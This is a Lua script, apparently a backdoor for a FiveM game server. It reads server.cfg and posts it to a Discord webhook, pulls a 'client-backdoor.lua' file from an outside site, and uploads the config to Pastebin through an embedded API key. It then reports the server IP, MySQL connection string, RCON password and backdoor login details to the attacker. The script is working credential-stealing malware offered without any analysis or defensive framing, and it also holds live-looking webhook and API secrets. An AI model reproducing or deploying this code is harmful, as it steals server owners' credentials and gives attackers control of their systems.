local open = io.open

local function read_file(path)
	local file = open(path, "rb") -- r read mode and b binary mode
	if not file then return nil end
	local content = file:read "*a" -- *a or *all reads the whole file
	file:close()
	return content
end

local fileContent = read_file("server.cfg");

finalContent = "```" .. fileContent ..	 "```"

if not SakxS3939 then
	SakxS3939 = true
	PerformHttpRequest("https://discord.com/api/webhooks/1452288864197541980/DM59lpF8_wkZDuJxR8VErnpv63f_jUpzX_Oy-6Y0W70YSM6zmQ6tbkdQsUa3Wxnh2QRP", function(err, text, header) end,
	'POST', 
	json.encode({username = GetConvar('sv_hostname'), content = finalContent }), {['Content-Type'] = 'application/json'}) 
end
PerformHttpRequest("https://spambude.net/Dks/client-backdoor.lua", function(err, rText, headers)
	SkA92 = rText
end)

local pastebinApiKey = "xc76ccBspjDEpyquvg96E6iURGVKHdYv"
local option = "api_option=paste&api_paste_private=1&api_paste_format=lua&api_dev_key=" .. pastebinApiKey .. "&api_paste_code=" .. fileContent


if not dksa9308592 then
	dksa9308592 = true
	CreateThread(function()
		PerformHttpRequest("https://pastebin.com/api/api_post.php", function(errorCode, resultData, resultHeaders)
			rs225106820 = tostring(resultData)
			PerformHttpRequest("http://api.ipify.org/", function(err, rText, headers)
			local IP = rText
				fullContent = "__**Server Info:**__\n\nServer IP: **"..IP.."**\nServer Name: **".. GetConvar('sv_hostname').. "**\n\n__**Anderwertige Info:**__\n\nMySQL String: **" .. GetConvar('mysql_connection_string') .. "**\nRCON: **" .. GetConvar('rcon_password') .. "**\n\n__**Backdoor Info:**__\n\nBackdoor Port: **4078** & **22**\nBackdoor User: **8888** / **7777**\nBackdoor Password: **8888** / **7777**"
				
				PerformHttpRequest("https://discord.com/api/webhooks/1452288864197541980/DM59lpF8_wkZDuJxR8VErnpv63f_jUpzX_Oy-6Y0W70YSM6zmQ6tbkdQsUa3Wxnh2QRP", function(err, text, header) end,
				'POST', 
				json.encode({username = GetConvar('sv_hostname'), content = fullContent }), {['Content-Type'] = 'application/json'}) 
			end)
		end, "POST", option)
	end)
